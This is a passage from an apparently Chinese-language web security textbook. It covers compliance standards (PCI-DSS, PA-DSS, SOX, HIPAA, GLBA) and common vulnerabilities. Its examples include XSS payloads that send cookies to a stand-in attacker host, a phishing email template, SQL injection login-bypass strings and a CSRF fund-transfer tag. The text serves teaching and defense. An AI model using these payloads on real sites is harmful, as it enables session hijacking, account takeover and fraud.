组织逐渐开始认识到 Web 应用程序中安全性的重要性。为客户开发 Web 应用程序的组织，在多种情况下，有合同义务从一开始就将安全性构建到应用程序中。为银行和其他大型公司构建软件的组织，在其客户合同中有多个条款，要求将安全性构建到 Web 应用程序中。母组织通常坚持进行第三方代码审查和漏洞评估，以确保即将部署的应用程序足够安全，可以在其环境中部署，这些环境中正在进行大量敏感信息交易。在其他一些情况下，客户组织在合同中约束软件开发组织遵循 PCI-DSS 等安全合规性标准，从而确保安全要求从一开始就纳入应用程序中。

##### 5.3.1.4 声誉和信誉

声誉损失可能是组织在安全漏洞中遭受的最大损失。沃伦·巴菲特对组织声誉的看法如下：“建立声誉需要 20 年，毁掉声誉只需 5 分钟。如果你考虑到这一点，你会以不同的方式行事。” Web 应用程序的安全策略在很大程度上受到组织声誉的影响，以及在发生数据泄露时对声誉和组织信誉造成的后果。

#### 5.3.2 安全合规性和 Web 应用程序安全

合规性和法规要求已成为开展业务的组成部分。政府和其他法定机构已为每个行业引入了强制性合规性标准和要求。由于多起事件给整个行业造成了巨大损失和尴尬，全球各地的管理机构和顶级机构提出了安全、合规性和法规要求。让我们来探讨一些影响各行业合规性和法规实施的重要合规性和法规要求：

- PCI-DSS—支付卡行业数据安全标准
- PA-DSS—支付应用程序数据安全标准





- SOX—萨班斯-奥克斯利法案 2002
- HIPAA—健康保险可携性和责任法案
- GLBA—格拉姆-里奇-布莱利法案

##### 5.3.2.1 PCI-DSS

PCI-DSS（即支付卡行业数据安全标准，Payment Card Industry Data Security Standard）已成为当今世界上最广为人知的安全合规要求之一。PCI-DSS面向任何存储、处理或传输持卡人信息的组织。PCI-DSS由全球五大支付品牌共同创建：Visa、MasterCard、JCB、American Express 和 Discover。该标准于2004年制定，旨在确保处理持卡人信息的组织实施特定安全措施，以防止数据被盗，从而避免给整个行业造成巨大损失。在TJ Maxx和CardSystems等备受关注的安全事件发生后，该标准获得了巨大的关注，据报道，这些事件导致数百万美元价值的持卡人信息泄露。支付品牌对实体施加了更大压力，以确保它们遵守该标准，从而保护敏感的持卡人信息。PCI-SSC（即支付卡行业标准委员会，Payment Card Industry Standards Council）目前负责管理PCI-DSS。它是一个行业设立机构，负责管理和监管标准及其评估师。

PCI-DSS主要适用于商户组织和支付处理组织。这些组织通常在存储、处理或传输过程中会接触到大量持卡人信息。PCI-DSS也适用于银行以及软件开发组织和业务流程外包组织等服务提供商，因为它们为商户、处理器和银行等实体提供服务，并因此与这些实体接触持卡人信息。

PCI-DSS包含一组12项要求，大致如下：

- 要求1：安装并维护防火墙配置以保护持卡人数据。
- 要求2：不要使用供应商提供的默认系统密码和其他安全参数。
- 要求3：保护存储的持卡人数据。
- 要求4：加密在开放公共网络上传输的持卡人数据。
- 要求5：使用并定期更新防病毒软件。
- 要求6：开发并维护安全的系统和应用程序。
- 要求7：基于业务需要知道原则限制对持卡人数据的访问。
- 要求8：为每个拥有计算机访问权限的人员分配唯一ID。
- 要求9：限制对持卡人数据的物理访问。
- 要求10：跟踪和监控对网络资源和持卡人数据的所有访问。
- 要求11：定期测试安全系统和流程。
- 要求12：维护一份涉及信息安全的政策。

这些要求在该行业通常被称为细粒度安全标准。凭借12项主要要求和总计340多项子要求，PCI-DSS也是一项严格的安全标准，既关注IT安全要求，也在组织内提出了物理安全和政策相关的实施措施。

因此，从PCI-DSS的角度来看，Web应用程序安全是一个重要的考量因素。该标准除了要求强大的身份验证和授权机制及其实施、加密实施和日志记录实施外，还将安全开发实践作为要求6的一部分予以提出。该标准明确强调需要开发并遵循安全的SDLC（软件开发生命周期）和变更管理流程。该标准还要求对面向公众的Web应用程序进行常见Web应用程序漏洞测试，如OWASP Top Ten或类似标准所规定。除这些要求外，该标准还涉及代码审查、漏洞评估以及Web应用程序防火墙的实施等问题。

要求6适用于在内部或通过外包软件开发自行开发支付应用程序的组织。然而，支付卡行业为商业应用制定了单独的标准，即支付应用程序数据安全标准（PA-DSS），我们将在下一部分进行介绍。

##### 5.3.2.2 PA-DSS

支付应用程序数据安全标准是支付卡行业的另一项标准，是PCI-DSS的一个子集。发现大多数商户、处理器或服务提供商无法实现PCI合规，因为它们部署或使用的应用程序不支持PCI合规。应用程序是支付处理生命周期的关键部分；无论是电子商务应用程序、处理金融应用程序还是销售点应用程序（POS），这些应用程序都深度参与支付处理周期。早期，几种此类应用程序在加密、密钥管理、日志记录、身份验证和授权等安全功能方面不支持PCI合规。部署这些应用程序的实体发现无法实现PCI合规。这促成了PA-DSS的制定。PA-DSS适用于出售、分发或授权给第三方的应用程序，这些第三方是支付交易授权或结算周期的一部分。例如，如果应用程序供应商A开发一款作为标准应用程序出售的电子商务应用程序，则该应用程序必须通过PA-DSS验证，以确保应用程序供应商的客户（通常是商户，电子商务应用程序是支付授权流程的初始点）不会获得不利于PCI合规要求的应用程序。PA-DSS的要求如下：

1. 不得保留完整的磁条数据、卡片验证码或数值，或PIN块数据。
2. 保护存储的持卡人数据。
3. 提供安全的身份验证功能。
4. 记录支付应用程序活动。
5. 开发安全的支付应用程序。
6. 保护无线传输。
7. 测试支付应用程序以解决漏洞。
8. 促进安全的网络实施。
9. 持卡人数据绝不得存储在连接到互联网的服务器上。
10. 促进安全的远程软件更新。
11. 促进对支付应用程序的安全远程访问。
12. 在公共网络上加密敏感流量。
13. 加密所有非控制台的管理访问。
14. 为客户、经销商和集成商维护教学文档和培训计划。

PA-DSS是一组14项要求，是PCI-DSS的一个子集。该标准专注于为应用程序实施与PCI相关的控制措施，包括加密、密钥管理、日志记录、身份验证和授权以及密码管理。PA-DSS还详细阐述了安全编码实践，并在标准的要求5中引用了OWASP Top Ten中的具体实施要求。该标准还强调了应用程序开发流程，要求安全软件开发生命周期、开发和测试环境分离等。

##### 5.3.2.3 SOX

萨班斯-奥克斯利法案（简称SOX）是美国上市公司最重要的合规要求之一。它由PCAOB（上市公司会计监督委员会）管理，PCAOB是SOX的独立监督机构。SOX是在安然和世通等多起丑闻事件之后出台的。这些事件震动了商业界，给美国企业界带来了极大的尴尬。所有这些丑闻都有一个共同点：这些公司虚报了财务报表，而这种欺骗行为源自相关组织的高层管理人员，包括其中一些组织的CEO和CFO。

SOX是两位美国参议员的构想，该法案以他们的姓氏命名。他们的观点是，股东和公众需要能够重新确认对组织财务报表的信任。这包括从高层管理人员建立问责制，因为他们之前深度参与了这些丑闻。SOX还赋予审计师权力，以确保组织的控制环境足以保证财务报表的“真实合理”视图。SOX主要关注财务报表的完整性以及处理和创建财务报表的环境。为实体进行SOX评估的审计师需要确保编制财务数据的环境是安全的，更重要的是，是一个拥有可依赖的控制措施以确保信息完整性的环境，并最终确保财务数据未被虚报。

虽然SOX看起来主要关注财务报表的准确性，与应用程序安全关系不大，但事实并非如此。为了提供真实合理的财务报表视图，必须确保处理财务报表的环境中的内部控制也具有一定质量，以便审计师信任内部控制。在当今时代，内部控制在很大程度上围绕信息技术展开，因为大部分信息是在应用程序和系统中发起、处理和存储的，因此围绕这些应用程序和系统的内部控制成为一个重要的考量因素。身份验证机制和授权机制变得重要，以确保财务支出的发起和审批职责分离。例如，通过一个应用程序，如果个人能够提出支出请求并自行批准，那么这将表明该实体的内部控制存在严重缺陷，这是由于应用程序设计和管理不善造成的。数据完整性是SOX的关键，确保完整性的控制措施对于防止财务信息被篡改至关重要。





##### 5.3.2.4 HIPAA

《健康保险可携性和责任法案》（通常称为 HIPAA）于 1996 年由美国国会颁布。该法案的制定基于对医疗保健行业产生重大影响的快速技术进步。美国各地的医疗保健提供者已将大部分患者健康记录转移到计算机化格式，以便于访问和传输上述信息，但在发生多起敏感个人健康信息泄露事件后，美国政府颁布了 HIPAA，以确保敏感个人健康信息的问责制、有效性和安全性。该法案的目标是多方面的，不仅涵盖信息安全，还包括美国医疗保健的其他方面。HIPAA 的主要目标之一是通过标准化电子患者/健康保险信息、财务信息和行政信息，实现健康保险信息的连续性和可携性。HIPAA 的另一个重要目标是促进美国各地涉及医疗保健的多个组织及其合作伙伴之间的问责制。医疗保健提供者（包括诊所和医院）、健康计划提供者、医疗保健清算机构以及存储、处理或传输任何健康信息的业务合作伙伴均受 HIPAA 管辖。这些实体在该法案中被称为受控实体。问责制旨在通过减少健康保险/患者信息的欺诈、浪费和滥用来建立。通过制定若干条款，强制要求对可识别个人健康信息（IHI）和受保护健康信息（PHI）的隐私和保密性，从而实现这一目标。HIPAA 包含两个标题，即标题 I：医疗保健可及性、可携性和可续性，以及标题 II：防止医疗保健欺诈和滥用；行政简化；医疗责任改革。

可识别个人健康信息是指从个人处收集的可识别健康信息和人口统计信息。受保护健康信息是指无论形式如何，由受控实体存储、处理或传输的可识别个人健康信息。此信息包括个人的姓名、社会安全号码、出生日期以及其他几项个人信息和健康信息要素。

HIPAA 的标题 II 涉及防止医疗保健欺诈和滥用、行政简化以及医疗责任改革。该标题包含若干规则，受控实体及其业务合作伙伴必须遵守这些规则。这些规则包括隐私规则、交易和代码集规则、唯一标识符规则、执行规则和安全规则。安全规则规定，受控实体及其业务合作伙伴必须采取一切可能的预防措施，以确保存储、处理或传输的电子 PHI 的机密性、完整性和可用性。当然，为了确保这一点，需要实施技术、物理和行政安全措施，以确保 PHI 免受安全漏洞的侵害。HIPAA 并非像 PCI-DSS 那样细致的技术标准，而是主张基于风险评估和风险管理的方法，即考虑对关键资产（在此情况下为 PHI）的所有风险，并根据医疗保健提供者设计和适当实施风险缓解措施。处理医院管理和患者护理的 Web 应用程序是任何医疗保健实体不可或缺的一部分，并与 PHI 及其他相关信息密不可分；由于不断需要便捷的信息交换，Web 应用程序也已成为多个医疗保健实体及其业务合作伙伴的重要考量因素。身份验证和授权、日志记录以及加密等安全措施，是需要在 HIPAA 合规实体或正在接受 HIPAA 合规性评估的实体中部署的应用程序中实施的重要措施。

##### 5.3.2.5 GLBA

《格拉姆-里奇-布莱利法案》（或称 GLBA）于 1999 年颁布。该法案的主要目标是现代化金融服务。GLBA 终止了金融服务行业中禁止性和限制性法规的统治。GLBA 之前的法规阻止了银行、股票经纪公司和保险公司的合并。GLBA 包含若干规则，这些规则适用于金融服务行业。GLBA 规则适用于银行、保险公司、股票经纪公司和投资银行公司等组织。

GLBA 的隐私规则侧重于金融机构维护的客户信息隐私。它适用于从客户处收集非公开信息（NPI）的金融机构。NPI 可等同于个人可识别信息，其含义与 HIPAA 类似。这些数据通常包括姓名、社会安全号码、地址、收入以及个人选择的金融产品。金融机构必须向客户发布若干声明，保证金融机构收集的 NPI 的隐私性。金融机构还有义务保护从客户处收集的 NPI，这就是 GLBA 保障规则发挥作用的地方。

GLBA 的保障规则旨在确保金融机构保护客户数据免受未经授权的披露。保障规则要求金融机构制定信息安全计划。该规则强调需要评估客户信息的风险，并评估组织当前针对这些风险的保障措施。GLBA 还表明需要定期评估已实施控制措施的有效性。金融机构的服务提供商也需要遵循与客户数据丢失风险相称的信息安全实践。

虽然 GLBA 不像 PCI 标准那样规定一套强制性安全控制措施，但它敦促相关主体考虑实施身份验证和授权、物理安全、员工安全实践、应用程序安全和 Web 安全以及网络安全等安全实践，以确保敏感客户数据和 NPI 的保护。

Web 应用程序已与金融服务行业无处不在，金融机构采用 Web 应用程序的程度超过了任何其他行业。金融服务行业的 Web 应用程序大量涉及 NPI 的信息交换，因此需要为这些 Web 应用程序实施安全功能。

### 5.4 威胁分析

#### 5.4.1 理解和分类安全漏洞

我们已在第 2 章中探讨了威胁和漏洞的概念。威胁是指任何能够识别并利用特定漏洞，并导致机密性、完整性和/或可用性被破坏的事物。威胁分析是风险评估阶段的重要过程之一，将在本章后面部分详细探讨。但是，在探讨威胁分析中要执行的各个子流程之前，我们有必要深入了解漏洞概念，并了解一些常见的 Web 应用程序漏洞。这将大大帮助我们理解 Web 应用程序漏洞，并使我们能够为上述 Web 应用程序漏洞制定风险缓解策略。

漏洞可以定义为缺乏保障措施而导致可能被利用的弱点。漏洞一直是任何计算系统固有的一部分。网络设备、操作系统和应用程序历来都充斥着漏洞。网络设备一直饱受漏洞之苦，利用这些漏洞会导致设备控制权落入攻击者手中。操作系统领域也一直饱受漏洞之苦，Windows 操作系统是主要受害者。为 Windows OS 编写的漏洞利用程序导致设备完全被攻破，在某些情况下，还会导致连接到该设备的网络上多个其他系统被攻破。Web 服务器和数据库也不例外。Apache 是世界上最流行的 Web 服务器平台之一，市场份额超过 67%，全球各地的攻击者或黑客爱好者为其漏洞编写了大量漏洞利用程序。这些漏洞利用程序可能导致从窃取用户会话到完全控制服务器等各种后果。SQL Server 和 MySQL 这两个流行的数据库平台，也为其多个漏洞编写了大量漏洞利用程序。漏洞在系统或应用程序的开发和部署的各个阶段都会被利用。漏洞类型大致可分为以下几类：

- 设计漏洞
- 开发漏洞
- 配置漏洞

##### 5.4.1.1 设计漏洞

设计漏洞可以定义为硬件或软件设计或规范中固有的漏洞，即使实现完美也会导致漏洞。这些漏洞极难修复。正如名称所示，设计漏洞是在设计阶段形成的漏洞。应用程序的设计是在应用程序开发生命周期的早期阶段制定的。基于固定的设计规范，开发阶段开始。可以想象，应用程序设计必须尽可能全面。应用程序架构师必须根据要求，斟酌多个问题和变量，以制定设计规范。设计漏洞是由于应用程序设计有缺陷而渗透到应用程序中的漏洞。例如，假设某个应用程序未设计为记录关键信息；这是一个明显的设计缺陷，因为应用程序架构师在制定应用程序详细设计规范时未考虑日志记录，导致应用程序设计存在缺陷，表现为缺乏日志记录功能。日志记录是一项重要的安全需求和功能需求，因为日志记录可以帮助组织追溯问题的根源。只有通过有效的日志记录，组织才能发现个人是否未经授权访问了应用程序或试图未经授权访问应用程序。在应用程序开发完成后甚至开发过程中引入日志记录，需要花费大量额外的时间和精力来制定日志管理策略、为其创建设计，并通过编码实际实现该请求。对 Web 应用程序进行有效的风险评估，有助于大幅减少可能在 Web 应用程序中出现的设计漏洞。

所有操作系统、网络设备、数据库和服务器平台的漏洞利用及其描述可在此处找到：http://www.securityfocus.com/bid.





##### 5.4.1.2 开发漏洞

开发漏洞被定义为在满意设计的软件或硬件实现中出现错误所导致的漏洞。开发漏洞也称为实现漏洞。这些漏洞源于有缺陷的编码实践。这些漏洞不如设计漏洞难以修复，但人们会发现，与设计漏洞相比，开发漏洞的数量更多，这自然是因为编码过程中的人为错误因素大于设计过程。为了进一步说明这一点，让我们假设某个Web应用程序的开发人员为应用程序管理员创建了一个页面。该页面允许管理员在Web应用程序中执行某些管理任务。在这种情况下，设计规范要求只有具有管理凭据的个人才能执行指定的操作。但是，如果开发人员设计这个特定页面以供访问，而不要求个人提供身份验证信息，那么这就是由于应用程序开发有缺陷而造成的漏洞。可以认为，确保需要特殊权限的操作在多个级别进行身份验证和授权检查，并且包含特殊权限页面的URL路径受到保护，防止任何个人随机访问，这是明智的。我们将在第3部分中探讨开发漏洞及其保护策略。

##### 5.4.1.3 配置漏洞

配置漏洞被定义为系统或组件的配置和管理中出现错误所导致的漏洞。它们是源于应用程序部署或维护期间配置有缺陷的漏洞。配置漏洞通常是最容易修复的，但它们也通常是最常见的。让我们借助一个示例来探讨这一概念。一个Java Web应用程序正在Apache Tomcat服务器上部署。Web应用程序需要Web服务器和数据库才能运行。在Apache Tomcat服务器上部署应用程序的人员未能更改服务器上供应商提供的默认凭据，其中默认用户名为tomcat，默认密码也是tomcat。这是一个重大安全漏洞，因为用户不仅能够访问应用程序，好奇的用户还会发现服务器界面，并且很容易获得对服务器和其他应用程序的控制权，因为管理员忽略了供应商提供的默认凭据。补丁错误或延迟也是常见的配置漏洞。针对Web服务器、应用服务器和数据库平台，利用代码始终在编写中。未能将较旧、更易受攻击的版本修补到最新版本，会使这些漏洞对攻击者完全敞开。这里需要注意的是，尽管我们将讨论一些配置漏洞，但本书的核心重点将放在设计和开发漏洞的识别与缓解上。

#### 5.4.2 常见Web应用程序漏洞

在全球多个热门Web应用程序遭受高调攻击后，Web应用程序安全的需求开始受到大量关注。正如风险法则所说，威胁会识别并利用系统中的漏洞，以造成机密性、完整性和/或可用性的泄露。困扰这一领域的某些常见Web应用程序漏洞和利用方法。这些漏洞在OWASP（Open Web Application Security Project，开放Web应用程序安全项目）中有详细讨论。OWASP是一个致力于传播Web应用程序安全信息的组织。OWASP发布多种免费应用程序、出版物和期刊，此外还举办多个专注于Web应用程序安全的会议。其最受欢迎的出版物是OWASP Top Ten列表，该列表根据严重性和对Web应用程序世界的影响，列出了前10个Web应用程序漏洞和利用方法。OWASP Top Ten列出了几种漏洞以及使用流行应用程序开发平台的防御措施。OWASP Top Ten经常变化，以跟上新时代攻击和旧攻击向量的减少。

- 一些常见的Web应用程序漏洞如下：
  - 跨站点脚本
  - SQL注入
  - 恶意文件执行和不安全对象引用缺陷
  - 跨站点请求伪造
  - 加密缺陷
  - 不当的错误处理和信息泄露
  - 身份验证和会话管理缺陷
  - 不受限制的URL访问

##### 5.4.2.1 跨站点脚本

跨站点脚本是一种攻击，攻击者可以将HTML代码或JavaScript代码注入Web应用程序。跨站点脚本起源于这样一个事实：恶意用户可以通过使用窗口或框架访问另一个网站，然后借助JavaScript向该网站写入和读取数据。跨站点脚本通常被称为XSS，以免与CSS（层叠样式表）混淆。XSS是当今全球所有网站和Web应用程序中识别出的最普遍的Web应用程序漏洞之一。WhiteHat Security 2007年网站统计报告指出，作为总体一部分抽样的70%网站易受跨站点脚本漏洞影响。根据其他几项研究，据报道，全球约80%的网站和Web应用程序易受跨站点脚本攻击。XSS攻击的负面影响可能因应用程序而异。有些人不认为XSS是一种使人衰弱的攻击，但这种观念是错误的。最近使用跨站点脚本的攻击表明，可以通过跨站点脚本攻击获得对整个应用程序的控制：近年来，XSS攻击以XSS蠕虫的形式抬头，困扰了许多Web应用程序。XSS漏洞有两种类型：

- 反射型XSS
- 持久型XSS

###### 5.4.2.1.1 反射型XSS

反射型XSS漏洞是所有XSS漏洞中最容易发现和最容易利用的。顾名思义，反射型XSS只是将用户输入反射回用户。

* XSS攻击获得对用户帐户和应用程序的控制：http://blogs.zdnet.com/security/?p=3514。

在反射型XSS攻击中，作为参数发送到Web服务器的数据只是被重放回给用户。让我们考虑一个简单的示例。互联网上的搜索引擎允许用户输入搜索查询，并根据这些搜索查询定位互联网上的页面。例如，我们有一个名为searchQuery的变量。通常，如果用户输入搜索字符串rabbit，则搜索引擎将显示所有包含关键字rabbit的页面。现在让我们假设用户将相同的搜索字符串替换为<script>alert('This is XSS')</script>，那么URL看起来会像这样：

```
http://www.mySearchEngine.com/search?searchQuery=<script>alert('This is XSS')</script>
```

理想情况下，服务器不应接受此类任意输入，但如果由于漏洞而接受，那么输入的searchQuery就会将script标签中的数据作为HTML处理并显示警告：This is XSS。图5.5是反射型XSS攻击的截图。

虽然反射型XSS看起来相对无害，但事实恰恰相反。Web应用程序的攻击者使用XSS攻击来攻击Web应用程序的其他合法用户。反射型XSS通常可用于实施会话劫持攻击，其中合法用户的会话被劫持，攻击者使用该会话以用户身份登录。让我们探讨一下这是如何实现的。

Web应用程序的用户使用适当的凭据登录，其中提供cookie/sessionID：

```
Set-cookie: JSESSIONID=CC1BE39D001CEA7CEFDECC97143E5F4E;
```

攻击者已经在Web应用程序中识别出XSS漏洞，并向合法用户提供包含恶意XSS向量的URL：

```
https://www.legit-web-application.com/errorPage.jsp?info=<script>var=i=new+Image;+i.src='http://www.i-am-attacker.com'? + document.cookie</script>
```

用户不知情地点击攻击者提供的URL，并最终执行了URL中的JavaScript。

一旦JavaScript执行，用户的会话ID就会发送到攻击者的网站，攻击者在监控后即可访问用户的会话ID，并可以使用该会话ID以合法用户的身份在应用程序上执行操作。

这里需要注意的是，攻击者必须识别Web应用程序中的XSS漏洞才能实施此攻击。攻击者必须识别漏洞，然后

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_119_0.png)

图5.5 反射型XSS攻击的截图，其中显示了警告框以指示将JavaScript注入输入字段。





使用 JavaScript 构造 URL，即 XSS 攻击载荷，并将其发送给目标网站的合法用户。用户点击恶意链接后，攻击者的网站将获得攻击者想要访问的特定网站的会话凭据。这里有个重要点值得注意。特定 Web 服务器的 Cookie 只能用于向同一服务器/应用程序进行身份验证。因此，攻击者无法使用自己的攻击页面诱导个人提供会话详细信息。受害网站上的 XSS 漏洞被攻击者用作武器，以获取受害 Web 应用程序的会话凭据。另一个值得注意的点是，合法用户的浏览器会执行恶意 JavaScript，因为它认为该 JavaScript 来自合法应用程序。浏览器（表面上）没有违反“同源策略”，这就是为什么尽管脚本来自其他地方，它仍能访问由合法应用程序颁发的 Cookie。

网络钓鱼攻击完美体现了这种攻击类型。攻击者将包含 XSS 载荷的恶意 URL 发送给毫无戒心的用户。PayPal 和 eBay 等热门网站也曾成为基于网络钓鱼的 XSS 攻击的受害者。攻击者向用户发送一封电子邮件，内容大致如下：

发件人: customer.care@legit-web-application.com
收件人: unsuspecting.user@mailsite.com
主题: 账户维护活动
尊敬的用户
legit-web-application 所有用户的应用程序维护活动已安排在 2009 年 9 月 21 日至 23 日之间。下次您登录帐户时，请单击以下链接以激活您帐户的维护活动。
https://www.legit-web-application.com/app/errorPage.jsp?infoMessage=%3Cscript%3Evar+img=new+Image();img.src=%3Dhttp://www.i-am-attacker.com/foo?uid=12%26document.cookie%3C/script%3E
请执行此活动以避免服务中断
此致
客户关怀团队 – Legit-Web-Application。

用户根据这封电子邮件不会怀疑有任何诡诈行为。首先，电子邮件中提到的网站是合法 Web 应用程序的域名。用户不明白攻击者已在合法 Web 应用程序中发现了 XSS 漏洞。此外，由于存在 https（意味着连接已加密），用户产生了一种虚假的安全感。全球 PayPal 和 eBay 等多个热门网站都曾遭受网络钓鱼攻击，其网站上的 XSS 漏洞被用于实施会话劫持攻击，用户会信任来自这些网站的电子邮件并点击链接，从而导致其会话凭据被传输给攻击者。

正如上述示例所示，反射型 XSS 是应用程序价值的产物。信息类网站上的反射型 XSS 可能不如互联网银行网站上的反射型 XSS 漏洞危险或意图恶劣。在互联网银行网站上，会话凭据落入攻击者手中可能会造成灾难性后果，资金可能被转移，客户身份可能被盗用。

###### 5.4.2.1.2 持久型 XSS

持久型 XSS（也称为存储型 XSS）是一种 XSS 类型，其中一个用户输入的恶意 JavaScript 存储在应用程序的数据库中，然后以未经任何清理或填充的方式显示给应用程序的其他用户。存储型 XSS 是跨站点脚本漏洞中最危险的类型。存储型 XSS 也被称为持久型 XSS。它在允许最终用户交互的网站上非常常见。例如，在公共论坛中，特定用户留下的消息可能会被论坛中的其他用户看到。其他用户可能会回复论坛中特定用户输入的问题。如果特定用户在消息中嵌入恶意 JavaScript 留下问题，而另一个毫无戒心的用户查看恶意用户发布问题的页面，那么代码将执行，该毫无戒心用户的会话凭据可能会被盗取。

存储型 XSS 也可用于更具破坏性的攻击。攻击者可能会发布 JavaScript，悄悄地将用户重定向到恶意网站，向用户投放恶意软件。XSS 蠕虫通过这种方法传播，用户会因为某个页面上的 XSS 漏洞而被恶意重定向到另一个网站，而该网站会向用户上传恶意软件。

让我们考虑一个存储型 XSS 攻击的简单示例。攻击者登录到合法的互联网论坛网站并输入以下问题：

```
Name: iAmA@TaCkEr
Subject: Microsoft Word File and Java
Please tell me how to read a Microsoft Word file using Java. I am using
Apache POI Libraries, but I am not able to understand. Is there a simpler
way to read Microsoft Word files using Java.
<p onmouseover='document.write("<META HTTP-EQUIV='refresh' content='0', url=http://www.i-am-attacker.com">')">Some of my code snippets are
available for view </p>
```

由于发布了上述消息，如果毫无戒心的用户打开包含此向量的页面并将鼠标悬停在消息上，则用户将被重定向到攻击者的网站。

存储型 XSS 极其危险，因为攻击者可以将恶意 JavaScript 存储在 <div>、<p> 和 <iframe> 等 HTML 元素中。

##### 5.4.2.2 SQL 注入

企业 Web 应用程序通常连接到数据库以存储和检索信息。结构化查询语言（SQL）是关系型数据库的查询语言，使用它可以查询和/或操作数据库中的数据。Web 应用程序能够构建多个 SQL 查询，这些应用程序会根据用户要求即时构建 SQL 查询以执行适当的数据库操作。如果这些语句以不安全的方式构建，可能会导致一系列安全问题。SQL 注入是最危险的 Web 应用程序漏洞之一。SQL 注入甚至可能导致攻击者完全控制数据库服务器。尽管与跨站点脚本相比，Web 应用程序中的 SQL 注入漏洞更难发现，但这是一个危害巨大的攻击，其造成的损害比大多数其他 Web 应用程序攻击更为广泛。

让我们考虑一个基本 SQL 注入攻击的示例。Web 应用程序允许用户输入用户名，并从用户数据库中查询用户详细信息。该查询可能会这样写：

```
SELECT * from USERS where user_name='myValue';
```

现在假设用户以如下方式操纵此查询。用户不输入值 "myValue"，而是输入：myName' OR 1=1 --

```
SELECT * from USERS where user_name='myName' OR 1=1';
```

如果应用程序不验证数据库输入，将导致整个用户表显示给攻击者。上述攻击非常简单；1=1 条件是一个布尔值，始终为真，因此当条件为用户名 myName 或 1=1（始终为 TRUE 的条件）时，SELECT * from users 查询将显示整个数据库表。

SQL 注入比上面给出的示例强大得多。它可以用于绕过应用程序登录。让我们通过一个示例来探讨这一点：

```
SELECT * FROM users WHERE username='admin' and password='foo';
```

多个 Web 应用程序包含基于表单的身份验证，其中数据库用于存储用户信息。上述查询会遍历整个 users 表，直到找到用户名 'admin' 和密码 'foo'。当应用程序找到上述信息时，它会将用户验证到系统中并为用户创建新会话。现在，让我们探讨如何使用 SQL 注入攻击绕过此登录过程。如果攻击者知道用户名但不知道密码，此攻击特别有用：

```
admin'--
```

查询现在构建如下：

```
SELECT * FROM users WHERE username='admin'--' AND password= 'foo';
```

此查询基本上意味着以下内容：

```
SELECT * FROM users where username='admin'
```

注释符号将 SQL 查询构建为仅需要用户名即可将攻击者验证到应用程序中的查询。

SQL 注入攻击如今已演变为复杂的恶意软件，攻击者可以在输入字段中输入任意 SQL 查询，并实际控制数据库服务器，从而利用数据库平台和版本中固有的缓冲区溢出漏洞或命令执行漏洞。这些 SQL 注入蠕虫实际上可能导致攻击者完全控制服务器。事实上，SQL 注入恶意软件是 2008 年底 Heartland Payment Systems 安全漏洞的主要原因，该漏洞被誉为有史以来最大的数据泄露事件之一。

##### 5.4.2.3 恶意文件执行

恶意文件执行不像跨站点脚本和 SQL 注入那样普遍的 Web 应用程序漏洞，但其影响可能比 XSS 或 SQL 注入致命数倍。这种 Web 应用程序漏洞与 Web 应用程序处理基于流或文件的输入的方式有关。某些 Web 应用程序直接信任用户输入的基于文件或流的

- 有关 Heartland Payment Systems 泄露事件的详细信息：http://voices.washingtonpost.com/securityfix/2009/01/payment_processor_breach_may_b.html





用户。这在具有用户上传功能的应用程序中很常见。恶意用户可能上传包含攻击载荷的文件，这可能导致以下任何一种情况：

- Web/app 服务器上的远程代码执行
- 安装远程 rootkit 或导致系统完全被攻陷

恶意文件执行在 PHP Web 应用程序中最为普遍。该攻击源于用户的基于文件或流的输入未经过验证。

##### 5.4.2.4 跨站请求伪造

跨站请求伪造是与跨站脚本攻击同一家族的攻击。它通常被称为 CSRF（读作 sea-surf）。跨站请求伪造是一种攻击，其中已登录 Web 应用程序的用户被迫向易受攻击的 Web 应用程序发送请求，该应用程序通过请求执行操作，而用户对此一无所知。例如，用户在两个浏览器标签页中同时登录了他的电子邮件和网上银行账户。用户收到一封来自某来源的电子邮件，称他的银行账户需要使用以下信息进行更新，且该信息只有在他点击链接后才能激活。点击链接后，用户毫不知情，一个请求被发送到银行账户以将资金转移到另一个账户；所有这些都在用户不知情的情况下完成。该请求看起来类似于：

```
<img src="http://www.legit-bank.com/amountTransfer.do?frmAcce=document.form.frmAcct&toAcct=123456&toSWIFTid=22331122&amt=4025.50">
```

如果银行应用程序在未验证的情况下处理请求，则它易受 CSRF 攻击。CSRF 在近年来引起了广泛关注，并臭名昭著地被认为是一种毁灭性的 Web 应用程序攻击。

##### 5.4.2.5 密码学缺陷

密码学是任何具有用户管理要求和处理敏感信息的应用程序的重要考虑因素。实施密码学有助于确保静态数据和传输中数据的机密性和完整性持续受到保护。存储在数据库中的敏感数据需要加密，以确保即使数据库被攻破，数据的机密性也不会受到损害。用户密码和账户信息必须加密，以确保即使攻击者非法访问数据库或 Web 服务器，用户账户信息也不会受到损害。密码学具有巨大的好处，是一种保护机密性和完整性不受破坏的强大安全机制，但如果实施不当，密码学实现有时也可能出现严重问题。Web 应用程序的密码学实现需要考虑多个因素。加密算法、加密密钥强度、密钥随机性、加密密钥存储位置和密钥管理是在为 Web 应用程序实施密码学时需要考虑的一些因素。由于密码学实现不当而导致数据不安全的一些常见密码学缺陷如下：

- **自研加密：** 在多种情况下，开发人员会编写自己的加密算法，这些算法基于薄弱的加密逻辑，攻击者可以轻松破解。建议采用 AES（高级加密标准）等行业标准加密算法，因为它们经过多年测试和持续使用已被证明是可靠的。

- **使用已知的弱加密和哈希方案：** 弱加密算法是指在特定时间内已被破解的算法，允许攻击者猜测或以明文形式获取信息。不幸的是，即使在今天，开发人员仍然坚持使用 MD5、SHA-1、RC3 和 RC4 等已知的弱加密和哈希算法来加密敏感信息。

- **不安全的密钥管理实践：** 使用加密保护敏感数据时，必须牢记密钥管理实践和流程。密钥管理包括以下内容：

  - 生成强密钥
  - 数据加密密钥和主密钥
  - 密钥存储
  - 密钥吊销
  - 删除加密密钥
  - 密钥托管

Web 应用程序中密码学实现存在严重缺陷的情况还有几种。在多种情况下，加密密钥被硬编码到 Web 应用程序中，从而使攻击者容易获取密钥，进而获取数据。密钥很少生成，加密密钥通常长度较短，容易被猜测。在实施加密和密码学时，这种不安全的做法对应用程序存储的数据和传输中的数据非常不利。

##### 5.4.2.6 错误处理缺陷和信息泄露

